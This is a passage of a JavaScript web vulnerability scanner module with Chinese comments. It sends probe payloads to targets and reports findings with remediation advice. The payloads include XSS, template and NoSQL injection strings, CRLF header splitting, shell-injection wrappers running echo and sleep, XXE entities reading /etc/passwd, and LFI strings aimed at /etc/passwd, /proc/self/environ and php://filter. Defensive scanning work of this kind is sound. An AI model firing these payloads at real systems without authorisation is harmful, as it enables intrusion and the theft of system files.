// ── WAF ────────────────────────────────────────────────────────────────
export async function checkWaf(ctx, { url } = {}) {
  const result = await detectWaf({ http: ctx.http, url })
  const findings = []
  if (result.ok && result.waf) {
    findings.push(
      finding({
        check: 'waf',
        title: `前置 WAF：${result.waf.name}`,
        severity: 'info',
        confidence: result.waf.id === 'generic' ? 'likely' : 'confirmed',
        target: result.url,
        evidence: { waf: result.waf.id, evidence: result.waf.evidence, blocked: `${result.blocked}/${result.total}`, bypass: result.waf.bypass },
        remediation: '确认拦截规则与放行策略；评估是否需要源站直连或白名单。',
        tags: ['waf'],
      }),
    )
  }
  return { check: 'waf', url: result.url, findings, observed: { verdict: result.verdict, blocked: result.blocked, total: result.total, probes: result.probes.slice(0, 6) } }
}

export async function checkWafBypass(ctx, { url, param = 'q', payload = '<script>alert(1)</script>' } = {}) {
  const wafRes = await detectWaf({ http: ctx.http, url })
  const res = await testBypass({ http: ctx.http, url, param, payload, waf: wafRes.waf })
  const findings = []
  if (res.ok) {
    findings.push(
      finding({
        check: 'waf-bypass',
        title: `WAF 绕过：${res.passed} 个变体未被拦截`,
        severity: 'medium',
        confidence: 'likely',
        target: res.url,
        parameter: param,
        payload: res.winners[0]?.text || '',
        evidence: {
          waf: res.waf,
          rawBlocked: res.raw.blocked,
          winners: res.winners.slice(0, 5).map((w) => ({ label: w.label, status: w.status })),
        },
        remediation: '补齐编码/规范化层规则；对参数做解码后再匹配；源站不要裸奔。',
        tags: ['waf'],
      }),
    )
  }
  return { check: 'waf-bypass', url: res.url, findings, observed: { waf: res.waf, raw: res.raw, tested: res.tested, passed: res.passed, winners: res.winners.slice(0, 5) } }
}

// ── 浏览器侧 / 协议侧（白帽只读） ───────────────────────────────────────
const CANARY_ORIGIN = 'https://peel-cors.example'

export async function checkCors(ctx, { url } = {}) {
  const findings = []
  const res = await ctx.http.request(url, { headers: { Origin: CANARY_ORIGIN } })
  const h = res.headers || {}
  const acao = String(h['access-control-allow-origin'] || '')
  const acac = String(h['access-control-allow-credentials'] || '')
  const reflect = acao === CANARY_ORIGIN
  let preflight = null
  try {
    const pre = await ctx.http.request(url, {
      method: 'OPTIONS',
      headers: { Origin: CANARY_ORIGIN, 'Access-Control-Request-Method': 'GET', 'Access-Control-Request-Headers': 'authorization' },
    })
    preflight = { status: pre.status, acao: pre.headers?.['access-control-allow-origin'] || '', methods: pre.headers?.['access-control-allow-methods'] || '' }
  } catch {
    preflight = null
  }
  const base = {
    check: 'cors',
    target: res.url,
    evidence: { acao, acac, preflight, origin: CANARY_ORIGIN },
  }
  if ((reflect || acao === '*') && acac.toLowerCase() === 'true') {
    findings.push(finding({ ...base, title: 'CORS 反射任意来源且允许携带凭据', severity: 'high', confidence: 'confirmed', remediation: '使用固定来源白名单；不要直接回显 Origin；凭据接口禁止通配。', refs: ['https://portswigger.net/web-security/cors'], tags: ['cors', 'browser'] }))
  } else if (reflect) {
    findings.push(finding({ ...base, title: 'CORS 反射任意来源（未带凭据）', severity: 'medium', confidence: 'confirmed', remediation: '若接口返回敏感数据，改为白名单校验。', tags: ['cors', 'browser'] }))
  } else if (acao === 'null') {
    findings.push(finding({ ...base, title: 'CORS 允许 null 来源', severity: 'medium', confidence: 'confirmed', remediation: '拒绝 null/沙箱来源。', tags: ['cors', 'browser'] }))
  }
  return { check: 'cors', url: res.url, findings, observed: { acao, acac, reflect, preflight } }
}

export async function checkClickjacking(ctx, { url } = {}) {
  const res = await ctx.http.get(url)
  const h = res.headers || {}
  const xfo = String(h['x-frame-options'] || '')
  const csp = String(h['content-security-policy'] || '')
  const frameAncestors = (csp.match(/frame-ancestors\s+([^;]+)/i) || [])[1] || ''
  const findings = []
  const evidence = { xfo, frameAncestors, csp: truncate(csp, 200) }
  if (!xfo && !frameAncestors) {
    findings.push(finding({ check: 'clickjacking', title: '未设置 X-Frame-Options / CSP frame-ancestors', severity: 'medium', confidence: 'confirmed', target: res.url, evidence, remediation: "设置 CSP frame-ancestors 'self'（现代）或 X-Frame-Options: DENY/SAMEORIGIN（兼容）。", refs: ['https://owasp.org/www-community/attacks/Clickjacking'], tags: ['clickjacking', 'headers'] }))
  } else if (/allowall/i.test(xfo) || /\bframe-ancestors\s+\*/i.test(csp)) {
    findings.push(finding({ check: 'clickjacking', title: '框架嵌套策略允许任意来源', severity: 'medium', confidence: 'confirmed', target: res.url, evidence, remediation: '收紧 frame-ancestors / X-Frame-Options。', tags: ['clickjacking', 'headers'] }))
  }
  return { check: 'clickjacking', url: res.url, findings, observed: evidence }
}

const CSRF_TOKEN_RE = /(csrf|xsrf|authenticity|__requestverificationtoken|anti[-_]?forgery|token)/i

export async function checkCsrf(ctx, { url } = {}) {
  const page = await ctx.http.get(url)
  const forms = extractForms(page.text, page.url)
  const postForms = forms.filter((f) => f.method === 'POST')
  const weak = postForms.filter((f) => !(f.inputs || []).some((name) => CSRF_TOKEN_RE.test(name)))
  const findings = []
  if (weak.length) {
    findings.push(
      finding({
        check: 'csrf',
        title: `${weak.length} 个 POST 表单未见 CSRF Token`,
        severity: weak.length === postForms.length ? 'medium' : 'low',
        confidence: 'likely',
        target: page.url,
        evidence: { forms: weak.slice(0, 10).map((f) => ({ action: f.action, inputs: f.inputs })), totalPostForms: postForms.length },
        remediation: '为状态变更请求加同步令牌或 SameSite=Strict Cookie + Origin 校验；不要只依赖 Referer。',
        refs: ['https://owasp.org/www-community/attacks/csrf'],
        tags: ['csrf', 'browser'],
      }),
    )
  }
  return { check: 'csrf', url: page.url, findings, observed: { forms: forms.length, postForms: postForms.length, weak: weak.length } }
}

export async function checkHostHeader(ctx, { url } = {}) {
  const evil = 'peel-host.example'
  const baseline = await ctx.http.get(url)
  const findings = []
  const hits = []
  for (const header of ['Host', 'X-Forwarded-Host', 'X-Forwarded-Server', 'X-Host']) {
    let res
    try {
      res = await ctx.http.get(url, { headers: { [header]: evil } })
    } catch {
      continue
    }
    const location = String(res.headers?.location || '')
    const reflectedBody = String(res.text || '').includes(evil)
    const reflectedLocation = location.includes(evil)
    if (reflectedBody || reflectedLocation) {
      hits.push({ header, status: res.status, reflectedBody, reflectedLocation })
      findings.push(
        finding({
          check: 'hostheader',
          title: `${header} 被应用信任并回显`,
          severity: reflectedLocation ? 'high' : 'medium',
          confidence: 'confirmed',
          target: res.url,
          payload: `${header}: ${evil}`,
          evidence: { header, status: res.status, reflectedBody, reflectedLocation, excerpt: reflectedBody ? excerpt(res.text, evil) : location, baselineStatus: baseline.status },
          remediation: '按白名单校验 Host/X-Forwarded-*；生成绝对 URL 时使用配置的规范域名。',
          refs: ['https://portswigger.net/web-security/host-header'],
          tags: ['host-header', 'injection'],
        }),
      )
    }
  }
  return { check: 'hostheader', url: baseline.url, findings, observed: { hits } }
}

export async function checkCachePoison(ctx, { url } = {}) {
  const evil = 'peel-cache.example'
  const u = normalizeUrl(url)
  if (!u) throw new ProbeError('URL 非法', 'BAD_URL')
  u.searchParams.set('peelcb', makeMarker('cb', 8))
  const res = await ctx.http.get(u.href, { headers: { 'X-Forwarded-Host': evil, 'Cache-Control': 'no-cache' } })
  const h = res.headers || {}
  const cacheHeaders = ['x-cache', 'cf-cache-status', 'x-proxy-cache', 'age', 'x-varnish', 'x-cache-status']
    .filter((k) => h[k] !== undefined)
    .map((k) => `${k}: ${h[k]}`)
  const reflected = String(res.text || '').includes(evil)
  const findings = []
  if (reflected && cacheHeaders.length) {
    findings.push(
      finding({
        check: 'cachepoison',
        title: '未键控头被回显且响应参与缓存',
        severity: 'medium',
        confidence: 'tentative',
        target: res.url,
        payload: `X-Forwarded-Host: ${evil}`,
        evidence: { cacheHeaders, excerpt: excerpt(res.text, evil), note: '已带随机 cache-buster，只做单次验证，未污染共享缓存' },
        remediation: '把影响响应的头加入缓存键，或在边缘剥离不可信转发头。',
        refs: ['https://portswigger.net/web-security/web-cache-poisoning'],
        tags: ['cache', 'injection'],
      }),
    )
  }
  return { check: 'cachepoison', url: res.url, findings, observed: { reflected, cacheHeaders, status: res.status } }
}

export async function checkMethods(ctx, { url } = {}) {
  const findings = []
  let options = null
  try {
    const res = await ctx.http.request(url, { method: 'OPTIONS' })
    const allow = String(res.headers?.allow || '')
    options = { status: res.status, allow }
    const risky = allow.split(',').map((s) => s.trim().toUpperCase()).filter((m) => ['PUT', 'DELETE', 'PATCH', 'TRACE'].includes(m))
    if (risky.length) {
      findings.push(
        finding({
          check: 'methods',
          title: `OPTIONS 声明了高风险方法：${risky.join(',')}`,
          severity: 'low',
          confidence: 'confirmed',
          target: res.url,
          evidence: { allow },
          remediation: '在网关层只放行业务需要的方法。',
          tags: ['http', 'methods'],
        }),
      )
    }
  } catch {
    options = null
  }
  try {
    const res = await ctx.http.request(url, { method: 'TRACE' })
    const body = String(res.text || '')
    if (res.status === 200 && /TRACE/i.test(body)) {
      findings.push(
        finding({
          check: 'methods',
          title: 'TRACE 方法开启（XST 风险）',
          severity: 'medium',
          confidence: 'confirmed',
          target: res.url,
          evidence: { status: res.status, excerpt: truncate(body.replace(/\s+/g, ' '), 200) },
          remediation: '禁用 TRACE/TRACK。',
          tags: ['http', 'methods'],
        }),
      )
    }
  } catch {
    /* TRACE 被拒绝是正常情况 */
  }
  return { check: 'methods', url, findings, observed: { options } }
}

export async function checkSourceMap(ctx, { url, maxAssets = 8 } = {}) {
  const page = await ctx.http.get(url)
  const findings = []
  const maps = []
  const scripts = [...new Set([...String(page.text || '').matchAll(/<script[^>]+src=["']([^"']+)["']/gi)].map((m) => {
    try {
      return new URL(m[1], page.url).href
    } catch {
      return ''
    }
  }).filter(Boolean))].slice(0, maxAssets)
  for (const script of scripts) {
    let res
    try {
      res = await ctx.http.get(script)
    } catch {
      continue
    }
    const ref = String(res.text || '').match(/\/\/[#@]\s*sourceMappingURL=([^\s*]+)/)
    if (!ref) continue
    const mapUrl = new URL(ref[1], script).href
    try {
      const mapRes = await ctx.http.get(mapUrl)
      if (mapRes.status !== 200 || !/"sources"\s*:/.test(mapRes.text || '')) continue
      maps.push({ script, mapUrl, bytes: mapRes.length })
      findings.push(
        finding({
          check: 'sourcemap',
          title: 'Source Map 可公开下载（可还原前端源码）',
          severity: 'medium',
          confidence: 'confirmed',
          target: mapUrl,
          evidence: { script, mapUrl, bytes: mapRes.length, excerpt: truncate(mapRes.text, 200) },
          remediation: '生产构建关闭 sourcemap，或只上传到内部错误监控平台。',
          refs: ['https://owasp.org/www-project-top-ten/2017/A6_2017-Security_Misconfiguration'],
          tags: ['exposure', 'sourcemap'],
        }),
      )
    } catch {
      /* map 取不到不算问题 */
    }
  }
  return { check: 'sourcemap', url: page.url, findings, observed: { scripts: scripts.length, maps } }
}

export async function checkSsti(ctx, { url, param } = {}) {
  requireParam(url, param)
  const baseline = await ctx.http.get(url)
  const payloads = ['{{7*7}}', '${7*7}', '<%= 7*7 %>', '#{7*7}', '*{7*7}', '@(7*7)']
  const findings = []
  for (const payload of payloads) {
    let res
    try {
      res = await ctx.http.get(withParam(url, param, payload))
    } catch (error) {
      if (error.code === 'SCOPE_DENIED') throw error
      continue
    }
    const body = String(res.text || '')
    if (body.includes('49') && !String(baseline.text || '').includes('49')) {
      findings.push(
        finding({
          check: 'ssti',
          title: '服务端模板表达式被求值（SSTI）',
          severity: 'high',
          confidence: 'confirmed',
          target: res.url,
          parameter: param,
          payload,
          evidence: { status: res.status, excerpt: excerpt(body, '49'), baselineStatus: baseline.status },
          remediation: '不要把用户输入拼进模板；使用沙箱模板/固定参数。',
          refs: ['https://portswigger.net/web-security/server-side-template-injection'],
          tags: ['ssti', 'injection'],
        }),
      )
      return { check: 'ssti', url: res.url, findings }
    }
  }
  return { check: 'ssti', url, findings, observed: { tested: payloads.length } }
}

export async function checkNoSqli(ctx, { url, param } = {}) {
  requireParam(url, param)
  const baseline = await ctx.http.get(url)
  const baseValue = getParam(url, param) || '1'
  const variants = [
    { label: 'array-ne', value: { [`${param}[$ne]`]: 'x' } },
    { label: 'array-gt', value: { [`${param}[$gt]`]: '' } },
    { label: 'regex', value: { [`${param}[$regex]`]: '.*' } },
  ]
  const findings = []
  for (const variant of variants) {
    const u = normalizeUrl(url)
    if (!u) continue
    for (const [k, v] of Object.entries(variant.value)) u.searchParams.set(k, v)
    let res
    try {
      res = await ctx.http.get(u.href)
    } catch (error) {
      if (error.code === 'SCOPE_DENIED') throw error
      continue
    }
    const sim = similarity(baseline.text, res.text)
    const changed = res.status !== baseline.status || Math.abs((res.length || 0) - (baseline.length || 0)) > 32 || sim < 0.92
    if (changed) {
      findings.push(
        finding({
          check: 'nosqli',
          title: 'NoSQL 操作符注入改变响应',
          severity: 'medium',
          confidence: 'tentative',
          target: res.url,
          parameter: param,
          payload: JSON.stringify(variant.value),
          evidence: { variant: variant.label, status: res.status, baselineStatus: baseline.status, length: res.length, baselineLength: baseline.length, similarity: Number(sim.toFixed(3)), baseValue },
          remediation: '对输入做类型白名单（字符串/数字），拒绝对象与操作符；查询层强制 schema。',
          refs: ['https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection'],
          tags: ['nosqli', 'injection'],
        }),
      )
      break
    }
  }
  return { check: 'nosqli', url, findings, observed: { variants: variants.length } }
}

export async function checkCrlf(ctx, { url, param } = {}) {
  requireParam(url, param)
  const payloads = ['%0d%0aX-Peel-Crlf%3a%20peel', 'peel%0d%0aX-Peel-Crlf%3a%20peel']
  const findings = []
  for (const payload of payloads) {
    let res
    try {
      res = await ctx.http.get(withParam(url, param, payload))
    } catch (error) {
      if (error.code === 'SCOPE_DENIED') throw error
      continue
    }
    const headerHit = res.headers?.['x-peel-crlf']
    const bodyHit = /^\s*X-Peel-Crlf\s*:/im.test(String(res.text || '').slice(0, 400))
    if (headerHit || bodyHit) {
      findings.push(
        finding({
          check: 'crlf',
          title: 'CRLF 注入（响应头/响应体被拆分）',
          severity: 'high',
          confidence: 'confirmed',
          target: res.url,
          parameter: param,
          payload,
          evidence: { status: res.status, headerHit: Boolean(headerHit), bodyHit, excerpt: truncate(String(res.text || '').replace(/\s+/g, ' '), 240) },
          remediation: '对写入响应头的输入做 CR/LF 过滤或编码；升级受影响的框架。',
          refs: ['https://owasp.org/www-community/attacks/CRLF_Injection'],
          tags: ['crlf', 'injection'],
        }),
      )
      break
    }
  }
  return { check: 'crlf', url, findings, observed: { tested: payloads.length } }
}

// ── v4.1 新增：命令注入 / XXE / LFI / Java 生态 ────────────────────────

const CMDI_WRAPPERS = [
  { id: 'semicolon', wrap: (c) => `;${c}` },
  { id: 'pipe', wrap: (c) => `|${c}` },
  { id: 'and', wrap: (c) => `&&${c}` },
  { id: 'subshell', wrap: (c) => `$(${c})` },
  { id: 'backtick', wrap: (c) => '`' + c + '`' },
  { id: 'newline', wrap: (c) => `%0a${c}` },
]

/**
 * 命令注入：用 `echo TOKEN$((7*7))` 做"求值证明"。
 * 关键区分——目标把 `$((7*7))` 求值成 49 才算执行；原样回显 `$((7*7))` 只是反射。
 */
export async function checkCmdi(ctx, { url, param, delaySeconds } = {}) {
  requireParam(url, param)
  const out = []
  const seed = getParam(url, param) ?? '1'
  const token = makeMarker('cmdi').replace(/[^a-z0-9]/gi, '').slice(0, 12).toLowerCase()
  const expression = `echo ${token}$((7*7))`
  const expected = `${token}49`
  const baseline = await sampleBaseline(ctx, url, { samples: 2 })
  let tested = 0
  let proved = false

  for (const wrapper of CMDI_WRAPPERS) {
    const payload = `${seed}${wrapper.wrap(expression)}`
    tested += 1
    let res
    try {
      res = await ctx.http.get(withParam(url, param, payload))
    } catch (error) {
      if (error.code === 'SCOPE_DENIED') throw error
      continue
    }
    const body = res.text || ''
    if (!body.includes(expected)) continue
    const rawEcho = body.includes('$((7*7))')
    const graded = gradeConfidence({ marker: true, control: !rawEcho, repeats: 2, noise: baseline.noise.minSimilarity })
    out.push(
      attachFromResponse(
        finding({
          check: 'cmdi',
          title: rawEcho ? '疑似命令注入（求值标记出现，但响应同时含原始表达式）' : '命令注入（算术展开被目标端求值）',
          severity: 'critical',
          confidence: rawEcho ? 'likely' : graded.level,
          target: res.url,
          parameter: param,
          payload,
          evidence: {
            wrapper: wrapper.id,
            marker: expected,
            arithmeticEvaluated: !rawEcho,
            reasons: graded.reasons,
            score: graded.score,
            excerpt: excerpt(body, expected),
          },
          remediation: '禁止拼接 shell；用参数数组调用（execFile/spawn）并对输入做白名单校验；容器内最小权限。',
          refs: ['https://owasp.org/www-community/attacks/Command_Injection'],
          tags: ['cmdi', 'rce'],
        }),
        { url: res.url, res },
      ),
    )
    proved = true
    break
  }

  // 无回显时的延时证明：两点采样，两次都成立才 likely
  const delay = Number(delaySeconds ?? ctx.cfg.probe?.delaySeconds ?? 5)
  const timeUrl = (d) => withParam(url, param, `${seed};sleep ${d ?? delay}`)
  timeUrl.baseline = () => url
  let timing = null
  try {
    timing = await timingProbe(ctx, timeUrl, { delaySeconds: delay, attempts: 2 })
  } catch (error) {
    if (error.code === 'SCOPE_DENIED') throw error
  }
  if (timing && (timing.confirmed || timing.single)) {
    out.push(
      finding({
        check: 'cmdi',
        title: timing.confirmed ? '命令注入（sleep 延时两次独立复现）' : '疑似命令注入（单次 sleep 延时）',
        severity: 'critical',
        confidence: timing.confirmed ? 'likely' : 'tentative',
        target: url,
        parameter: param,
        payload: `${seed};sleep ${delay}`,
        evidence: { ...timing },
        remediation: '同回显型：禁止 shell 拼接，改用参数数组并做输入白名单。',
        tags: ['cmdi', 'time-based'],
      }),
    )
  }

  return { check: 'cmdi', url, findings: out, observed: { tested, markerProved: proved, timing } }
}

const XXE_FILE_TARGETS = [
  { path: 'file:///etc/passwd', signature: /root:[^:\n]*:0:0:/, label: '/etc/passwd' },
  { path: 'file:///c:/windows/win.ini', signature: /\[fonts\]|\[extensions\]/i, label: 'win.ini' },
  { path: 'file:///etc/hostname', signature: /^[a-z0-9][a-z0-9.-]{1,60}$/im, label: '/etc/hostname' },
]

function xxeBody({ entity, wrapper = 'peel' } = {}) {
  return `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE ${wrapper} [ <!ENTITY xxe SYSTEM "${entity}"> ]>
<${wrapper}><name>&xxe;</name></${wrapper}>`
}

/**
 * XXE：文件读取 + 带外回传两路。
 * 只读文件（passwd/win.ini/hostname），不写、不执行。
 */
export async function checkXxe(ctx, { url, body = '' } = {}) {
  const out = []
  const oastServer = ctx.oast && ctx.oast.available !== false ? ctx.oast : null
  const oast = oastServer ? oastServer.newToken('xxe') : null
  let tested = 0

  const attempts = []
  if (body) attempts.push({ xml: body, label: 'custom' })
  else for (const t of XXE_FILE_TARGETS) attempts.push({ xml: xxeBody({ entity: t.path }), label: t.label, signature: t.signature })

  for (const attempt of attempts) {
    tested += 1
    let res
    try {
      res = await ctx.http.post(url, attempt.xml, { headers: { 'Content-Type': 'application/xml' } })
    } catch (error) {
      if (error.code === 'SCOPE_DENIED') throw error
      continue
    }
    const text = res.text || ''
    const signature = attempt.signature || XXE_FILE_TARGETS.find((t) => t.label === attempt.label)?.signature
    if (signature && signature.test(text)) {
      const graded = gradeConfidence({ callback: false, control: true, repeats: 1 })
      out.push(
        attachFromResponse(
          finding({
            check: 'xxe',
            title: `XXE 文件读取（${attempt.label}）`,
            severity: 'critical',
            confidence: graded.level === 'tentative' ? 'likely' : graded.level,
            target: res.url,
            payload: attempt.xml,
            evidence: { file: attempt.label, excerpt: excerpt(text, (text.match(signature) || [''])[0]), reasons: graded.reasons },
            remediation: '禁用外部实体（XMLConstants.FEATURE_SECURE_PROCESSING、disallow-doctype-decl）；改用 JSON。',
            refs: ['https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing'],
            tags: ['xxe', 'file-read'],
          }),
          { url: res.url, res },
        ),
      )
      return { check: 'xxe', url, findings: out, observed: { tested } }
    }
  }

  if (oast && oastServer) {
    tested += 1
    try {
      const res = await ctx.http.post(url, xxeBody({ entity: oast.url }), { headers: { 'Content-Type': 'application/xml' } })
      const hit = await oastServer.waitFor(oast.token, Number(ctx.cfg?.probe?.oastWaitMs ?? 4000))
      if (hit) {
        out.push(
          finding({
            check: 'xxe',
            title: 'XXE 带外回传（目标解析了外部实体并发起请求）',
            severity: 'critical',
            confidence: 'confirmed',
            target: res.url,
            payload: xxeBody({ entity: 'OAST_URL' }),
            evidence: { oast: oast.url, token: oast.token, callback: true, status: res.status },
            remediation: '同文件读取：彻底禁用 DOCTYPE 与外部实体。',
            tags: ['xxe', 'oob'],
          }),
        )
      }
    } catch (error) {
      if (error.code === 'SCOPE_DENIED') throw error
    }
  }

  return { check: 'xxe', url, findings: out, observed: { tested, oast: Boolean(oast) } }
}

const LFI_PAYLOADS = [
  { payload: '../../../../etc/passwd', label: 'relative' },
  { payload: '....//....//....//....//etc/passwd', label: 'dot-filter-bypass' },
  { payload: '..%2f..%2f..%2f..%2fetc%2fpasswd', label: 'url-encoded' },
  { payload: '/etc/passwd', label: 'absolute' },
  { payload: 'php://filter/convert.base64-encode/resource=index.php', label: 'php-filter-base64' },
  { payload: 'file:///etc/passwd', label: 'file-scheme' },
  { payload: '../../../../../../etc/hosts', label: 'etc-hosts' },
  { payload: 'C:\\windows\\win.ini', label: 'win-ini' },
  { payload: 'WEB-INF/web.xml', label: 'web-xml' },
  { payload: '/proc/self/environ', label: 'proc-environ' },
]

const LFI_SIGNATURES = [
  { re: /root:[^:\n]*:0:0:/, label: '/etc/passwd', severity: 'critical' },
  { re: /127\.0\.0\.1\s+localhost|::1\s+localhost/, label: '/etc/hosts', severity: 'medium' },
  { re: /\[fonts\]|\[extensions\]/i, label: 'win.ini', severity: 'critical' },
  { re: /<web-app|xmlns="http:\/\/java\.sun\.com/, label: 'WEB-INF/web.xml', severity: 'critical' },
  { re: /\b(?:PATH|HOME|PWD)=[^\s]{2,}/, label: '/proc/self/environ', severity: 'high' },
  { re: /(?:^|\n)[A-Za-z0-9+/]{80,}={0,2}(?:\n|$)/, label: 'php://filter base64', severity: 'high' },
]

/** LFI：覆盖相对/绝对/wrapper/scheme 四类写法，命中即读到了文件内容。 */
export async function checkLfi(ctx, { url, param, payloads = LFI_PAYLOADS } = {}) {
  requireParam(url, param)
  const out = []
  const baseline = await sampleBaseline(ctx, url, { samples: 2 })
  let tested = 0
  for (const item of payloads) {
    tested += 1
    let res
    try {
      res = await ctx.http.get(withParam(url, param, item.payload))
    } catch (error) {
      if (error.code === 'SCOPE_DENIED') throw error
      continue
    }
    const text = res.text || ''
    if (diceSimilarity(baseline.text, text) > baseline.noise.minSimilarity - 0.02 && lengthDeltaRatio(baseline.text, text) < 0.1) continue
    const hit = LFI_SIGNATURES.find((s) => s.re.test(text))
    if (!hit) continue
    const graded = gradeConfidence({ control: true, repeats: 1, noise: baseline.noise.minSimilarity })
    out.push(
      attachFromResponse(
        finding({
          check: 'lfi',
          title: `本地文件包含/路径穿越（读取 ${hit.label}）`,
          severity: hit.severity,
          confidence: graded.level === 'tentative' ? 'likely' : graded.level,
          target: res.url,
          parameter: param,
          payload: item.payload,
          evidence: {
            technique: item.label,
            file: hit.label,
            excerpt: excerpt(text, (text.match(hit.re) || [''])[0], 60),
            reasons: graded.reasons,
          },
          remediation: '用固定映射表代替路径拼接；规范化后校验 realpath 是否仍在允许目录内；禁用 php://、file:// 等 wrapper。',
          refs: ['https://owasp.org/www-community/attacks/Path_Traversal'],
          tags: ['lfi', 'traversal'],
        }),
        { url: res.url, res },
      ),
    )
    break
  }
  return { check: 'lfi', url, findings: out, observed: { tested } }
}

function lengthDeltaRatio(a = '', b = '') {
  const base = Math.max(String(a).length, String(b).length, 1)
  return Math.abs(String(b).length - String(a).length) / base
}

/**
 * Java 生态：指纹 + 只读验证（Actuator/Jolokia/Druid/Nacos/Shiro/Fastjson/Struts2…）。
 * 不做反序列化利用；载荷矩阵只作为文本附在 evidence 里。
 */
export async function checkJava(ctx, { url, maxPaths = 12 } = {}) {
  const detected = await detectJavaStack(ctx, { url, maxPaths })
  const out = []
  for (const hit of detected.hits) {
    out.push(
      finding({
        check: 'java',
        title: `${hit.product} 暴露（${hit.path}）`,
        severity: hit.severity,
        confidence: 'confirmed',
        target: hit.url,
        evidence: {
          technique: hit.id,
          product: hit.product,
          path: hit.path,
          status: hit.status,
          cve: hit.cve,
          ...hit.evidence,
        },
        remediation: hit.remediation,
        refs: hit.cve.map((c) => `https://nvd.nist.gov/vuln/detail/${c}`),
        tags: hit.tags,
      }),
    )
  }
  if (detected.shiro?.present) {
    out.push(
      finding({
        check: 'java',
        title: 'Shiro rememberMe 反序列化入口存在（默认 key 需在靶场单独验证）',
        severity: 'high',
        confidence: 'likely',
        target: detected.base,
        evidence: {
          technique: 'shiro-rememberme',
          product: 'Apache Shiro',
          setCookie: detected.shiro.evidence?.setCookie,
          candidateKeys: detected.shiro.keys?.length || 0,
          keyHint: detected.shiro.keys?.slice(0, 3).map((k) => k.key),
          payloads: JAVA_PAYLOAD_MATRIX.shiro,
        },
        remediation: '升级 Shiro ≥ 1.7 并更换 rememberMe 密钥（CBC 随机 IV）；不要把密钥写进代码/配置样例。',
        refs: ['https://shiro.apache.org/security.html'],
        tags: ['java', 'shiro', 'deserialization'],
      }),
    )
  }
  if (detected.fastjson?.present) {
    out.push(
      finding({
        check: 'java',
        title: `Fastjson 解析入口${detected.fastjson.autotypeDisabled ? '（autoType 已关闭）' : '（autoType 状态未知）'}`,
        severity: detected.fastjson.autotypeDisabled ? 'medium' : 'high',
        confidence: 'likely',
        target: detected.base,
        evidence: { technique: 'fastjson-autotype', product: 'Fastjson', status: detected.fastjson.status, excerpt: detected.fastjson.excerpt, payloads: JAVA_PAYLOAD_MATRIX.fastjson },
        remediation: '升级 fastjson ≥ 1.2.83 或迁移 fastjson2，并开启 safeMode。',
        refs: ['https://github.com/alibaba/fastjson/wiki/security_update_20220523'],
        tags: ['java', 'fastjson', 'deserialization'],
      }),
    )
  }
  if (detected.struts?.present) {
    out.push(
      finding({
        check: 'java',
        title: 'Struts2 入口存在（.action 后缀命中）',
        severity: 'medium',
        confidence: 'tentative',
        target: `${detected.base}/index.action`,
        evidence: { technique: 'struts2-action', product: 'Struts2', payloads: JAVA_PAYLOAD_MATRIX.struts2 },
        remediation: '升级 Struts ≥ 2.5.33/6.3.0.1，并核对 OGNL 白名单与 Content-Type 校验。',
        tags: ['java', 'struts2'],
      }),
    )
  }
  return {
    check: 'java',
    url,
    findings: out,
    observed: { ...detected, summary: summarizeJava(detected) },
  }
}

// ── 注册表 ─────────────────────────────────────────────────────────────
export const CHECKS = {
  headers: { fn: checkHeaders, needsParam: false, destructive: false, desc: '安全响应头 / Cookie / CORS' },
  xss: { fn: checkXss, needsParam: true, destructive: false, desc: '反射型 XSS' },
  sqli: { fn: checkSqli, needsParam: true, destructive: false, desc: '布尔 + 时间盲注' },
  ssrf: { fn: checkSsrf, needsParam: true, destructive: false, desc: '带外回连 / 内网回显' },
  idor: { fn: checkIdor, needsParam: true, destructive: false, desc: '水平越权' },
  authbypass: { fn: checkAuthBypass, needsParam: false, destructive: false, desc: '访问控制绕过矩阵' },
  jwt: { fn: checkJwt, needsParam: false, destructive: false, desc: 'JWT alg=none / 弱密钥' },
  traversal: { fn: checkTraversal, needsParam: true, destructive: false, desc: '路径穿越' },
  upload: { fn: checkUpload, needsParam: false, destructive: true, desc: '上传与回读（破坏性）' },
  openredirect: { fn: checkOpenRedirect, needsParam: true, destructive: false, desc: '开放重定向' },
  graphql: { fn: checkGraphql, needsParam: false, destructive: false, desc: 'GraphQL 内省暴露' },
  waf: { fn: checkWaf, needsParam: false, destructive: false, desc: 'WAF 指纹' },
  'waf-bypass': { fn: checkWafBypass, needsParam: true, destructive: false, desc: 'WAF 编码绕过' },
  cors: { fn: checkCors, needsParam: false, destructive: false, desc: 'CORS 反射 / 凭据组合' },
  clickjacking: { fn: checkClickjacking, needsParam: false, destructive: false, desc: '点击劫持（XFO / frame-ancestors）' },
  csrf: { fn: checkCsrf, needsParam: false, destructive: false, desc: '表单 CSRF Token 缺失' },
  hostheader: { fn: checkHostHeader, needsParam: false, destructive: false, desc: 'Host / 转发头信任与回显' },
  cachepoison: { fn: checkCachePoison, needsParam: false, destructive: false, desc: '未键控头 + 缓存（单次验证）' },
  methods: { fn: checkMethods, needsParam: false, destructive: false, desc: 'OPTIONS / TRACE 方法暴露' },
  sourcemap: { fn: checkSourceMap, needsParam: false, destructive: false, desc: 'Source Map 公开' },
  ssti: { fn: checkSsti, needsParam: true, destructive: false, desc: '服务端模板注入' },
  nosqli: { fn: checkNoSqli, needsParam: true, destructive: false, desc: 'NoSQL 操作符注入' },
  crlf: { fn: checkCrlf, needsParam: true, destructive: false, desc: 'CRLF 响应头注入' },
  cmdi: { fn: checkCmdi, needsParam: true, destructive: false, desc: '命令注入（求值标记 + 延时双证）' },
  xxe: { fn: checkXxe, needsParam: false, destructive: false, desc: 'XXE 文件读取 / 带外回传' },
  lfi: { fn: checkLfi, needsParam: true, destructive: false, desc: '本地文件包含（含 wrapper）' },
  java: { fn: checkJava, needsParam: false, destructive: false, desc: 'Java 生态指纹（Actuator/Jolokia/Shiro/Fastjson）' },
  creds: { fn: checkCreds, needsParam: false, destructive: true, desc: '弱口令（破坏性）' },
  // ── v4.2 攻击面补强 ──
  race: { fn: checkRace, needsParam: false, destructive: false, desc: '并发竞态（限额/状态）' },
  ratelimit: { fn: checkRateLimit, needsParam: false, destructive: false, desc: '速率限制缺失' },
  'param-pollution': { fn: checkParamPollution, needsParam: true, destructive: false, desc: 'HTTP 参数污染 HPP' },
  domxss: { fn: checkDomXss, needsParam: false, destructive: false, desc: 'DOM 型 XSS 线索' },
  'second-order': { fn: checkSecondOrder, needsParam: true, destructive: false, desc: '二次注入线索' },
